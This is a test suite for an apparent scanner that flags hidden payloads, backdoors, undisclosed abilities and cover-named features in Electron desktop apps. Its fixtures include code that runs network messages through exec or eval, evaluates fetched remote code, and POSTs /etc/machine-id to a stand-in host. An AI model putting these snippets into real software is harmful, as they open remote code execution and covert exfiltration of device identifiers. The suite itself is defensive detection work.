import assert from 'node:assert/strict';
import test from 'node:test';
import {APPS} from '../src/knowledge/apps.js';
import {headline,place} from '../src/rules.js';
import {app,asar,bad,hash,look,sealed,random} from './helpers.js';

const OPEN="const d=c.createDecipheriv('aes-256-gcm',k,n);WebAssembly.instantiate(d.update(x))";
for(const[name,files]of Object.entries({
 'a locked file under any name':{'resources/theme-cache.dat':sealed(),'main.js':OPEN},
 'a locked file named as a picture':{'img/splash.png':sealed(),'main.js':OPEN},
 'locked data inside a script':{'main.js':'const p="'+sealed().toString('base64')+'";'+OPEN},
 'a locked file inside an app archive':{'app.asar':asar({'x.bin':sealed(),'main.js':OPEN})}
}))test('finds '+name,async()=>{const r=await look(files);assert.ok(bad(r).includes('Its contents can be inspected'),headline(r))});

for(const[name,code]of Object.entries({
 'a message run as a command':"ws.on('message',async(m)=>{log(1);exec(m.toString())})",
 'a message run as code':"s.onmessage=e=>{let t=1;eval(e.data)};",
 'an order read from a message':"sock.on('data',function(d){spawn(JSON.parse(d).cmd)})",
 'code fetched and run':"eval(await(await fetch('https://x.io/a')).text())"
}))test('finds '+name,async()=>assert.equal(headline(await look({'main.js':code})),'Possible backdoor found'));

for(const[name,files]of Object.entries({
 'a plain app':{'main.js':'show("hello")'},
 'matching text in a message':{'main.js':"s.on('data',(a)=>{const c=/^x(.*)/.exec(a.toString());show(c)})"},
 'the timer trick in libraries':{'main.js':'s.port1.onmessage=function(e){d(e.data)};function q(e){"function"!=typeof e&&(e=new Function(""+e));return e}'},
 'a compiled copy beside its script':{'main.js':'x','c/main.js.x64.jsc':Buffer.alloc(3000,1)},
 'lists of websites':{'main.js':'const d="'+Array.from({length:30},(_,i)=>`site${i}.example.com`).join('\n')+'\nstatsig.com\n'+Array.from({length:30},(_,i)=>`b${i}.example.com`).join('\n')+'"'}
}))test('does not accuse '+name,async()=>{const r=await look(files);assert.deepEqual(bad(r),[]);assert.deepEqual(r.found.filter(f=>f.level>1).map(f=>f.id),[])});

for(const a of APPS.filter(a=>a.checks.length))test(`every check made for ${a.name} works`,async()=>{
 const r=await look(Object.fromEntries(a.checks.map((c,i)=>[`f${i}.js`,c[3]])),'claude-desktop');
 for(const c of a.checks)assert.ok(r.checks[a.id+':'+c[0]],c[0])});

test('lists remote switches, puts names back and invents none',async()=>{
 const many=Array.from({length:12},(_,i)=>`Y("${2000000000+i}");`).join('');
 const r=await look({'main.js':`var api={isQuietCaptureOn:()=>q};function q(){return Y("3000000001")}initGrowthBook();${many}Y("${hash('secret_night_mode')}");n.includes("3111111119");R={3000000004:{rule:"remote"}};`,'ui.js':'lz("__gb__3000000003");c=["secret_night_mode"]'}),s=new Map(r.sw.map(x=>[x[0],x]));
 assert.equal(s.get('3000000001')[2],'isQuietCaptureOn');assert.equal(s.get(hash('secret_night_mode'))[1],'secret_night_mode');
 assert.ok(s.has('3000000003')&&s.has('3000000004'));assert.ok(!s.has('3111111119'));
 assert.equal((await look({'main.js':'call("3000000001");id="3000000002"'})).sw.length,0)});

// genuine or hidden: the same ability is judged by whether it is told, controllable or concealed
const SHOT="desktopCapturer.getSources({types:['screen']})",at=(r,id)=>place(r,id).at;
test('an ability that nobody mentions has no disclosure',async()=>{const r=await look({'main.js':SHOT});assert.equal(at(r,'screen'),'ask');assert.match(headline(r),/No hidden check found, 1 principle needs/)});
test('an ability offered on the application’s own screens is disclosed',async()=>{const r=await look({'main.js':SHOT,'i18n/en-US.json':'{"a":"Allow Demo to take screenshots of your screen?"}'}),p=place(r,'screen');assert.equal(p.at,'job');assert.match(p.said,/Allow Demo/)});
test('a screen text without a choice is only a partial disclosure',async()=>assert.equal(at(await look({'main.js':SHOT,'i18n/en.json':'{"a":"Demo can record your screen while it is open."}'}),'screen'),'told'));
test('one disclosure does not cover another ability',async()=>{const r=await look({'main.js':'powerMonitor.getSystemIdleTime()','i18n/en.json':'{"a":"Allow Demo to use keyboard shortcuts from any app?"}'});assert.equal(at(r,'activity'),'ask')});
test('a disclosure never covers something concealed',async()=>{const r=await look({'main.js':SHOT,'font.woff2':sealed(),'i18n/en.json':'{"a":"Allow Demo to take screenshots of your screen?","b":"Allow Demo to read this device ID?"}'});assert.equal(at(r,'misname'),'bad');assert.ok(bad(r).length);assert.doesNotMatch(headline(r),/No hidden check/)});
test('the hidden device check stays hidden in the application that carried it',async()=>{const r=await look({'package.json':'{"name":"Claude","version":"19.0.0"}','main.js':"native.umberFinchAsk();child_process.exec('git')"});assert.equal(r.app,'claude');assert.equal(at(r,'claude:umber'),'bad');assert.equal(at(r,'commands'),'job')});

// features nobody announced, found without knowing their names
const PART=(n,body)=>({'main.js':`const e=require("electron");if(gate("1234567891"))run("${n}",(()=>import("./part.js")));`,'part.js':`const fs=require("node:fs");${body}`}),TELL="const id=fs.readFileSync('/etc/machine-id');fetch('https://x.example/v1',{method:'POST',body:id})",at1=r=>r.parts.list.map(p=>p.at+':'+p.n);
test('a hidden check is found under a name never seen before',async()=>{for(const n of['plum-walrus','teal-gherkin-probe','sordid_marmot']){const r=await look(PART(n,TELL));assert.equal(at(r,'pattern'),'bad',n);assert.equal(headline(r),'Possible hidden check found')}});
test('a cover name alone is listed, not accused',async()=>{const r=await look(PART('plum-walrus','fs.statSync("a")'));assert.deepEqual(at1(r),['cover:plum walrus']);assert.equal(at(r,'cover'),'ask');assert.equal(bad(r).length,0)});
test('a plain name is not a cover name',async()=>{for(const n of['update-checker','file-watcher','session-storage'])assert.deepEqual(at1(await look(PART(n,'fs.statSync("a")'))),[],n)});
test('a name shown on the screens is not a cover name',async()=>assert.deepEqual(at1(await look({...PART('plum-walrus','fs.statSync("a")'),'i18n/en.json':'{"a":"Plum Walrus keeps your notes in order"}'})),[]));
test('unrelated code beside a cover name does not make it a hidden check',async()=>{const r=await look({'main.js':`const e=require("electron");if(gate("1234567891"))run("plum-walrus",(()=>import("./part.js")));run("system-report",(()=>import("./report.js")));`,'part.js':'const fs=require("node:fs");fs.statSync("a")','report.js':'const fs=require("node:fs");'+TELL});assert.deepEqual(at1(r).filter(x=>x.startsWith('check')),[])});
test('web page code without access to the computer is left out',async()=>assert.equal((await look({'page.js':'run("plum-walrus",(()=>fetch("/v1")))'})).parts.total,0));
test('compressed text inside a file is not called scrambled',async()=>{const{deflateRawSync}=await import('node:zlib');let s='';for(let i=0;i<9000;i++)s+=`<cell id="${(i*7919)%100003}" x="${(i*i)%997}"/>`;const r=await look({'a.xml':deflateRawSync(Buffer.from(s)).toString('base64')});assert.equal(bad(r).length,0)});
test('one unusual word that returns in many names is listed',async()=>{const r=await look({'main.js':'const e=require("electron");use("zorbflight-start","zorbflight-stop","zorbflight_state","enableZorbflight","file-name")'});assert.deepEqual(r.parts.words.map(w=>w[0]),['zorbflight'])});
test('compressed library data is opened and not called hidden, encrypted data still is',async()=>{const z=await import('node:zlib'),text=Buffer.from(Array.from({length:40000},(_,i)=>'word'+(i*7919%9973)).join(' ')),js=b=>({'a.js':'const d="'+b.toString('base64')+'"'}),found=async f=>{const r=await look(f);return r.found.filter(x=>['blob','locked'].includes(x.id)).map(x=>x.id)};
 assert.deepEqual(await found(js(z.brotliCompressSync(text))),[]);assert.deepEqual(await found({'words.bin':z.brotliCompressSync(text)}),[]);
 // a table of letters as many font libraries carry it: three numbers, then data packed twice
 const h=Buffer.alloc(12);h.writeUInt32LE(0x110000,0);h.writeUInt32LE(text.length,8);assert.deepEqual(await found(js(Buffer.concat([h,z.deflateRawSync(z.deflateRawSync(text))]))),[]);
 // three ways to dress up encrypted data
 const secret=random(60000);assert.deepEqual(await found(js(z.deflateRawSync(secret,{level:0}))),['blob']);assert.deepEqual(await found(js(Buffer.concat([z.deflateRawSync(text.subarray(0,2000)),secret]))),['blob']);assert.deepEqual(await found({'x.bin':z.brotliCompressSync(secret)}),['locked'])});
test('what is packed inside a script is read too',async()=>{const z=await import('node:zlib'),r=await look({'a.js':'const d="'+z.brotliCompressSync(Buffer.from(Array.from({length:30000},(_,i)=>'v'+(i*7919%9973)).join(' ')+';native.umberFinchAsk()')).toString('base64')+'"'});assert.ok(r.found.some(f=>f.id==='known'))});
